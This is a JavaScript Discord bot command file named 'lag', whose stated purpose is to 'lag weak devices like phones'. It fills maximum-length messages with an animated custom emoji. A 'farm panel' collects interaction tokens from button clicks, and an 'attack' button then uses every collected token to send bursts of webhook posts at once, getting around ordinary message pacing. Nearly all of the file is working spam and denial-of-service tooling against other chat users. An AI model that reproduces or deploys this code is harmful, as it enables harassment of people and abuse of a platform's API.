const { SlashCommandBuilder, MessageFlags, ActionRowBuilder, ButtonBuilder, ButtonStyle } = require('discord.js');
const { ContainerBuilder, TextDisplayBuilder, SeparatorBuilder } = require('../utils/container');
const fs = require('node:fs');
const path = require('node:path');
const { fetch } = require('undici');

const EMOJI_NAME = 'hi67';
const lagTokens = new Map();

function sendViaWebhook(appId, token, content, count) {
    const payload = JSON.stringify({ content });
    const url = `https://discord.com/api/v10/webhooks/${appId}/${token}`;
    const headers = { 'Content-Type': 'application/json' };
    Array(count).fill(0).forEach(() => {
        fetch(url, { method: 'POST', headers, body: payload }).catch(() => {});
    });
}

module.exports = {
    buttons: ['rynzen_lag_go'],
    data: new SlashCommandBuilder()
        .setName('lag')
        .setDescription('lag weak devices like phones etc')
        .addSubcommand(sub =>
            sub.setName('emoji')
                .setDescription('lag weak devices like phones etc')
                .addBooleanOption(opt =>
                    opt.setName('flash')
                        .setDescription('send messages instantly (no delay)')
                        .setRequired(false))
                .addBooleanOption(opt =>
                    opt.setName('button')
                        .setDescription('use button instead of uhh idk')
                        .setRequired(false))
                .addBooleanOption(opt =>
                    opt.setName('farm')
                        .setDescription('use the interaction farm panel for a bigger burst')
                        .setRequired(false)))
        .setIntegrationTypes(0, 1)
        .setContexts(0, 1, 2),

    async execute(interaction) {
        await interaction.deferReply({ flags: [MessageFlags.Ephemeral] });

        const emojiId = interaction.client.customEmojis?.[EMOJI_NAME];
        if (!emojiId) {
            return interaction.editReply({ content: 'emoji not loaded yet or missing from data folder. restart bot maybe.' });
        }

        const flash = interaction.options.getBoolean('flash') ?? false;
        const useButton = interaction.options.getBoolean('button') ?? false;
        const useFarm = interaction.options.getBoolean('farm') ?? false;

        const emojiStr = `<a:${EMOJI_NAME}:${emojiId}>`;
        const maxPerMsg = Math.floor(2000 / emojiStr.length);
        const content = emojiStr.repeat(maxPerMsg);

        if (useFarm) {
            let state = { tokens: [], attackStarted: false, msg: null };
            const expires = Math.floor((Date.now() + 600_000) / 1000);
            let updateTimeout = null;

            const scheduleUpdate = () => { clearTimeout(updateTimeout); updateTimeout = setTimeout(() => interaction.editReply({ components: generatePanel() }).catch(() => {}), 1500); };
            const farmRow = () => new ActionRowBuilder().addComponents(new ButtonBuilder().setCustomId(`lag_farm_${Date.now()}`).setLabel('farm').setStyle(ButtonStyle.Secondary));

            const generatePanel = () => {
                const isAttackDisabled = state.tokens.length === 0 || state.attackStarted;
                const c = new ContainerBuilder()
                    .addTextDisplayComponents(new TextDisplayBuilder().setContent('## lag farm panel'))
                    .addSeparatorComponents(new SeparatorBuilder())
                    .addTextDisplayComponents(new TextDisplayBuilder().setContent(
                        `webhooks farmed: **${state.tokens.length}**\n` +
                        `messages on attack: **${state.tokens.length * 5}**\n` +
                        `expires: <t:${expires}:R>`
                    ));

                if (state.msg) c.addTextDisplayComponents(new TextDisplayBuilder().setContent(`\n${state.msg}`));
                if (state.attackStarted) c.addSeparatorComponents().addTextDisplayComponents(new TextDisplayBuilder().setContent('**attacking...**'));

                const mainFarmRow = new ActionRowBuilder().addComponents( new ButtonBuilder().setCustomId('lag_farm_panel_1').setLabel('farm').setStyle(ButtonStyle.Secondary).setDisabled(state.attackStarted), new ButtonBuilder().setCustomId('lag_farm_panel_2').setLabel('farm').setStyle(ButtonStyle.Secondary).setDisabled(state.attackStarted), new ButtonBuilder().setCustomId('lag_farm_panel_3').setLabel('farm').setStyle(ButtonStyle.Secondary).setDisabled(state.attackStarted), new ButtonBuilder().setCustomId('lag_farm_panel_4').setLabel('farm').setStyle(ButtonStyle.Secondary).setDisabled(state.attackStarted) );
                const actionRow = new ActionRowBuilder().addComponents( new ButtonBuilder().setCustomId('lag_more_buttons').setLabel('more farm buttons').setStyle(ButtonStyle.Primary).setDisabled(state.attackStarted), new ButtonBuilder().setCustomId('lag_attack').setLabel('lag em').setStyle(ButtonStyle.Danger).setDisabled(isAttackDisabled) );

                return [c.toJSON(), mainFarmRow, actionRow];
            };

            const response = await interaction.editReply({ components: generatePanel(), withResponse: true }).catch(() => null);
            const msgObj = response?.resource?.message || response;
            if (!msgObj) return;
            const collector = msgObj.createMessageComponentCollector({ time: 600_000 });

            collector.on('collect', async i => {
                if (i.user.id !== interaction.user.id) return i.reply({ content: 'sybau', flags: [MessageFlags.Ephemeral] });
                state.msg = null;
                if (state.attackStarted) return i.deferUpdate();

                if (i.customId.startsWith('lag_farm')) {
                    await i.deferUpdate();
                    state.tokens.push(i);
                    if (i.customId.startsWith('lag_farm_panel')) scheduleUpdate();
                } else if (i.customId === 'lag_more_buttons') {
                    await i.deferUpdate();
                    for (let k = 0; k < 4; k++) {
                        const followupRes = await i.followUp({ components: [farmRow()], flags: [MessageFlags.Ephemeral], withResponse: true }).catch(()=>{});
                        const followupMsg = followupRes?.resource?.message || followupRes;
                        if (followupMsg) {
                            const subCollector = followupMsg.createMessageComponentCollector({ time: 600_000 });
                            subCollector.on('collect', async sub_i => {
                                if (sub_i.user.id !== interaction.user.id) return sub_i.reply({ content: 'sybau', flags: [MessageFlags.Ephemeral] });
                                if (state.attackStarted) return sub_i.deferUpdate();
                                await sub_i.deferUpdate(); state.tokens.push(sub_i); scheduleUpdate();
                            });
                        }
                    }
                } else if (i.customId === 'lag_attack') {
                    state.attackStarted = true;
                    await i.update({ components: generatePanel() });
                    const promises = state.tokens.map(tokenInteraction => {
                        return new Promise(resolve => {
                            sendViaWebhook(tokenInteraction.applicationId, tokenInteraction.token, content, 5);
                            resolve();
                        });
                    });
                    await Promise.allSettled(promises);
                    state.tokens = [];
                    state.attackStarted = false;
                    state.msg = 'attack finished. farm again if u want';
                    scheduleUpdate();
                }
            });

            collector.on('end', async () => {
                clearTimeout(updateTimeout);
                try {
                    const endPanel = new ContainerBuilder().addTextDisplayComponents(new TextDisplayBuilder().setContent('panel expired'));
                    const endRow = new ActionRowBuilder().addComponents(new ButtonBuilder().setCustomId('lag_expired').setLabel('expired').setStyle(ButtonStyle.Secondary).setDisabled(true));
                    await interaction.editReply({ components: [endPanel.toJSON(), endRow] });
                } catch {}
            });
        } else if (useButton) {
            const row = new ActionRowBuilder().addComponents(
                new ButtonBuilder().setCustomId('rynzen_lag_go').setLabel('click me').setStyle(ButtonStyle.Danger)
            );

            const response = await interaction.editReply({
                content: '',
                components: [row]
            });

            lagTokens.set(response.id, { appId: interaction.applicationId, token: interaction.token });
            setTimeout(() => lagTokens.delete(response.id), 900_000);

        } else {
            await interaction.editReply({ content: 'sending...' });

            if (flash) {
                sendViaWebhook(interaction.applicationId, interaction.token, content, 5);
            } else {
                for (let i = 0; i < 5; i++) {
                    interaction.followUp({ content, flags: [] }).catch(() => {});
                }
            }
            await interaction.editReply({ content: 'done.' }).catch(() => {});
        }
    },

    async executeButton(interaction) {
        if (interaction.customId === 'rynzen_lag_go') {
            await interaction.deferUpdate().catch(() => {});

            const emojiId = interaction.client.customEmojis?.[EMOJI_NAME];
            if (!emojiId) return;

            const emojiStr = `<a:${EMOJI_NAME}:${emojiId}>`;
            const maxPerMsg = Math.floor(2000 / emojiStr.length);
            const content = emojiStr.repeat(maxPerMsg);

            const cached = lagTokens.get(interaction.message.id);
            if (cached) {
                lagTokens.delete(interaction.message.id);
                sendViaWebhook(cached.appId, cached.token, content, 5);
                for (let i = 0; i < 5; i++) {
                    interaction.followUp({ content, flags: [] }).catch(() => {});
                }
            } else {
                for (let i = 0; i < 5; i++) {
                    interaction.followUp({ content, flags: [] }).catch(() => {});
                }
            }
        }
    }
};
